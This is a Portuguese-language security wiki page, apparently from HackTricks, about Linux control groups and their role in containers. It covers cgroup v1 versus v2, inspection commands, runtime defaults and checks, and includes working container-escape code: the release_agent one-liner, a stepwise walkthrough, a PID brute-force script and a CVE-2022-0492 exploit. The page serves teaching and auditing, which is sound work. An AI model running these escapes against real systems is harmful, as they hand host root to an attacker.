# <span class="translation-source-anchor" id="cgroups"></span>grupos de controle

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Visão geral

Os **grupos de controle** do Linux são o mecanismo do kernel usado para agrupar processos para fins de contabilização, limitação, priorização e aplicação de políticas. Se os namespaces tratam principalmente de isolar a visão dos recursos, os cgroups tratam principalmente de governar **quanto** desses recursos um conjunto de processos pode consumir e, em alguns casos, **com quais classes de recursos** eles podem interagir. Os contêineres dependem constantemente dos cgroups, mesmo quando o usuário nunca os acessa diretamente, porque quase todo ambiente de execução moderno precisa de uma forma de dizer ao kernel: "estes processos pertencem a esta carga de trabalho, e estas são as regras de recursos que se aplicam a eles".

É por isso que os mecanismos de contêineres colocam cada novo contêiner em sua própria subárvore de cgroup. Quando a árvore de processos está lá, o ambiente de execução pode limitar a memória, restringir o número de PIDs, ponderar o uso da CPU, regular a E/S e restringir o acesso a dispositivos. Em um ambiente de produção, isso é essencial tanto para a segurança em ambientes multi-inquilino quanto para uma simples boa organização operacional. Um contêiner sem controles de recursos significativos pode esgotar a memória, inundar o sistema com processos ou monopolizar a CPU e a E/S de maneiras que desestabilizem o host ou as cargas de trabalho vizinhas.

Do ponto de vista da segurança, os cgroups são importantes por dois motivos distintos. Primeiro, limites de recursos inadequados ou ausentes facilitam ataques de negação de serviço. Segundo, alguns recursos dos cgroups, especialmente em configurações mais antigas de **cgroup v1** , historicamente criaram mecanismos poderosos de escape quando podiam ser gravados de dentro de um contêiner.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 versus v2

Existem dois modelos principais de cgroup em uso. O **cgroup v1** expõe várias hierarquias de controladores, e relatos antigos de exploits costumam girar em torno da semântica peculiar e, às vezes, excessivamente poderosa disponível ali. O **cgroup v2** introduz uma hierarquia mais unificada e, em geral, um comportamento mais simples. As distribuições modernas estão adotando cada vez mais o cgroup v2, mas ainda existem ambientes mistos ou legados, o que significa que ambos os modelos continuam relevantes na análise de sistemas reais.

A diferença importa porque algumas das histórias mais famosas de escape de contêineres, como o abuso de **`release_agent`** no cgroup v1, estão muito especificamente ligadas ao comportamento mais antigo dos cgroups. Quem encontra um exploit de cgroup em um blog e o aplica cegamente a um sistema moderno que usa apenas cgroup v2 provavelmente entenderá mal o que é realmente possível no alvo.

Para abuso de entrada de namespace cgroup v2 envolvendo um descritor de migração herdado, consulte [namespace cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Inspeção

A maneira mais rápida de ver onde seu shell atual está é:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

O arquivo `/proc/self/cgroup` mostra os caminhos de cgroup associados ao processo atual. Em um host moderno com cgroup v2, geralmente você verá uma entrada unificada. Em hosts mais antigos ou híbridos, você poderá ver vários caminhos de controladores v1. Depois de saber o caminho, você pode inspecionar os arquivos correspondentes em `/sys/fs/cgroup` para ver os limites e o uso atual.

Em um host cgroup v2, os seguintes comandos são úteis:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Esses arquivos mostram quais controladores existem e quais são delegados a cgroups filhos. Esse modelo de delegação é importante em ambientes sem root e gerenciados pelo systemd, onde o runtime talvez só consiga controlar o subconjunto das funcionalidades de cgroups efetivamente delegado pela hierarquia pai.

## <span class="translation-source-anchor" id="lab"></span>Laboratório

Uma forma de observar cgroups na prática é executar um contêiner com limite de memória:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Você também pode experimentar um contêiner com limite de PIDs:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Esses exemplos são úteis porque ajudam a relacionar a opção do runtime à interface de arquivos do kernel. O runtime não impõe a regra por mágica; ele grava as configurações relevantes de cgroups e, em seguida, deixa o kernel aplicá-las à árvore de processos.

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso em tempo de execução

Docker, Podman, containerd e CRI-O dependem de cgroups como parte da operação normal. As diferenças geralmente não dizem respeito ao uso ou não de cgroups, mas a **quais padrões escolhem**, **como interagem com o systemd**, **como funciona a delegação sem root** e **quanto da configuração é controlado no nível do mecanismo em vez de no nível da orquestração**.

No Kubernetes, as solicitações e os limites de recursos acabam se tornando configurações de cgroups no nó. O caminho do YAML do Pod até a aplicação pelo kernel passa pelo kubelet, pelo runtime CRI e pelo runtime OCI, mas os cgroups continuam sendo o mecanismo do kernel que, por fim, aplica a regra. Em ambientes Incus/LXC, os cgroups também são muito usados, especialmente porque os contêineres de sistema costumam expor uma árvore de processos mais rica e expectativas operacionais mais semelhantes às de uma VM.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Configurações incorretas e escapes

A história clássica de segurança dos cgroups envolve o mecanismo gravável **cgroup v1 `release_agent`** . Nesse modelo, se um invasor pudesse gravar nos arquivos de cgroup apropriados, habilitar `notify_on_release` e controlar o caminho armazenado em `release_agent`, o kernel poderia acabar executando um caminho escolhido pelo invasor nos namespaces iniciais do host quando o cgroup ficasse vazio. Por isso, textos mais antigos dão tanta atenção à permissão de gravação nos controladores de cgroups, às opções de montagem e às condições de namespaces/capacidades.

Mesmo quando `release_agent` não está disponível, problemas com cgroups continuam sendo importantes. Um acesso a dispositivos excessivamente amplo pode tornar dispositivos do host acessíveis a partir do contêiner. A ausência de limites de memória e de PIDs pode transformar uma simples execução de código em uma negação de serviço (DoS) no host. Uma delegação fraca de cgroups em cenários sem root também pode levar os defensores a presumir, equivocadamente, que existe uma restrição, quando o runtime nunca teve capacidade de aplicá-la.

### <span class="translation-source-anchor" id="release_agent-background"></span>Contexto de `release_agent`

A técnica `release_agent` aplica-se apenas ao **cgroup v1**. A ideia básica é que, quando o último processo de um cgroup termina e `notify_on_release=1` está definido, o kernel executa o programa cujo caminho está armazenado em `release_agent`. Essa execução ocorre nos **namespaces iniciais do host**, o que transforma um `release_agent` gravável em um recurso para escapar do contêiner.

Para que a técnica funcione, o invasor geralmente precisa de:

- uma hierarquia **cgroup v1** com permissão de escrita
- capacidade de criar ou usar um cgroup filho
- capacidade de definir `notify_on_release`
- capacidade de gravar um caminho em `release_agent`
- um caminho que aponte para um executável do ponto de vista do host

### <span class="translation-source-anchor" id="classic-poc"></span>PoC clássico

A PoC histórica de uma linha é:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Esta PoC grava um caminho de payload em `release_agent`, aciona a liberação do cgroup e, em seguida, lê o arquivo de saída gerado no host.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Explicação passo a passo

A mesma ideia fica mais fácil de entender quando dividida em etapas.<sup>[[1]](#references)</sup>

1. Crie e prepare um cgroup com permissão de escrita:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Identifique o caminho do host correspondente ao sistema de arquivos do contêiner:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Coloque um payload acessível pelo caminho do host:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Acione a execução esvaziando o cgroup:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

O efeito é a execução do payload no host com privilégios de root do host. Em um exploit real, o payload geralmente grava um arquivo de prova, inicia um shell reverso ou modifica o estado do host.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Variante com caminho relativo usando `/proc/<pid>/root`

Em alguns ambientes, o caminho do host para o sistema de arquivos do contêiner não é evidente ou fica oculto pelo driver de armazenamento. Nesse caso, o caminho do payload pode ser expresso por meio de `/proc/<pid>/root/...`, em que `<pid>` é um PID do host pertencente a um processo no contêiner atual. Essa é a base da variante de força bruta com caminho relativo:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

O truque relevante aqui não é a força bruta em si, mas o formato do caminho: `/proc/<pid>/root/...` permite que o kernel resolva um arquivo dentro do sistema de arquivos do contêiner a partir do namespace do host, mesmo quando o caminho direto do armazenamento no host não é conhecido antecipadamente.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Variante CVE-2022-0492

Em 2022, a CVE-2022-0492 mostrou que a gravação em `release_agent` no cgroup v1 não verificava corretamente `CAP_SYS_ADMIN` no namespace de usuário **inicial** . Isso tornou a técnica muito mais viável em kernels vulneráveis, pois um processo de contêiner que pudesse montar uma hierarquia de cgroup podia gravar em `release_agent` sem já ter privilégios no namespace de usuário do host.<sup>[[3]](#references)</sup>

Exploração mínima:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Em um kernel vulnerável, o host executa `/proc/self/exe` com privilégios de root no host.

Para um abuso prático, comece verificando se o ambiente ainda expõe caminhos graváveis do cgroup v1 ou acesso perigoso a dispositivos:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Se `release_agent` estiver presente e puder ser gravado, você já está em território de escape legado:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Se o caminho do cgroup não levar a um escape, o próximo uso prático costuma ser negação de serviço ou reconhecimento:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Esses comandos mostram rapidamente se a carga de trabalho pode criar processos em massa, consumir memória agressivamente ou abusar de uma interface legada de cgroup gravável.

## <span class="translation-source-anchor" id="checks"></span>Verificações

Ao analisar um alvo, o objetivo das verificações de cgroup é descobrir qual modelo de cgroup está em uso, se o contêiner enxerga caminhos de controlador graváveis e se primitivas antigas de escape, como `release_agent`, são sequer relevantes.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

O que chama a atenção aqui:

- Se `mount | grep cgroup` mostrar **cgroup v1**, relatos mais antigos de escape tornam-se mais relevantes.
- Se `release_agent` existir e estiver acessível, isso merece investigação mais aprofundada imediatamente.
- Se a hierarquia de cgroup visível puder ser gravada e o contêiner também tiver recursos potentes, o ambiente merece uma análise muito mais cuidadosa.

Se você descobrir **cgroup v1**, montagens de controlador graváveis e um contêiner que também tenha recursos potentes ou proteção fraca do seccomp/AppArmor, essa combinação merece atenção cuidadosa. Os cgroups costumam ser tratados como um tema entediante de gerenciamento de recursos, mas, historicamente, fizeram parte de algumas das cadeias de escape de contêiner mais instrutivas, precisamente porque a fronteira entre "controle de recursos" e "influência sobre o host" nem sempre era tão nítida quanto se supunha.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Padrões do ambiente de execução

| Ambiente de execução / plataforma | Estado padrão | Comportamento padrão | Enfraquecimento manual comum |
| --- | --- | --- | --- |
| Docker Engine | Ativado por padrão | Os contêineres são colocados automaticamente em cgroups; os limites de recursos são opcionais, a menos que sejam definidos por meio de sinalizadores | omitir `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Ativado por padrão | `--cgroups=enabled` é o padrão; o padrão do namespace cgroup varia conforme a versão do cgroup (`private` no cgroup v2, `host` em algumas configurações do cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, acesso menos restrito a dispositivos, `--privileged` |
| Kubernetes | Ativado por padrão pelo runtime | Os pods e contêineres são colocados em cgroups pelo runtime do nó; o controle granular de recursos depende de `resources.requests` / `resources.limits` | omissão de solicitações/limites de recursos, acesso privilegiado a dispositivos, configuração incorreta do runtime no nível do host |
| containerd / CRI-O | Ativado por padrão | os cgroups fazem parte do gerenciamento normal do ciclo de vida | configurações diretas do runtime que flexibilizam os controles de dispositivos ou expõem interfaces graváveis legadas do cgroup v1 |

A distinção importante é que a **existência de cgroups** costuma ser padrão, enquanto as **restrições úteis de recursos** costumam ser opcionais, a menos que sejam configuradas explicitamente.



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Entendendo escapes de contêineres Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Escape de contêiner privilegiado - release_agent dos grupos de controle](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nova vulnerabilidade do Linux CVE-2022-0492 que afeta cgroups: os contêineres podem escapar?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
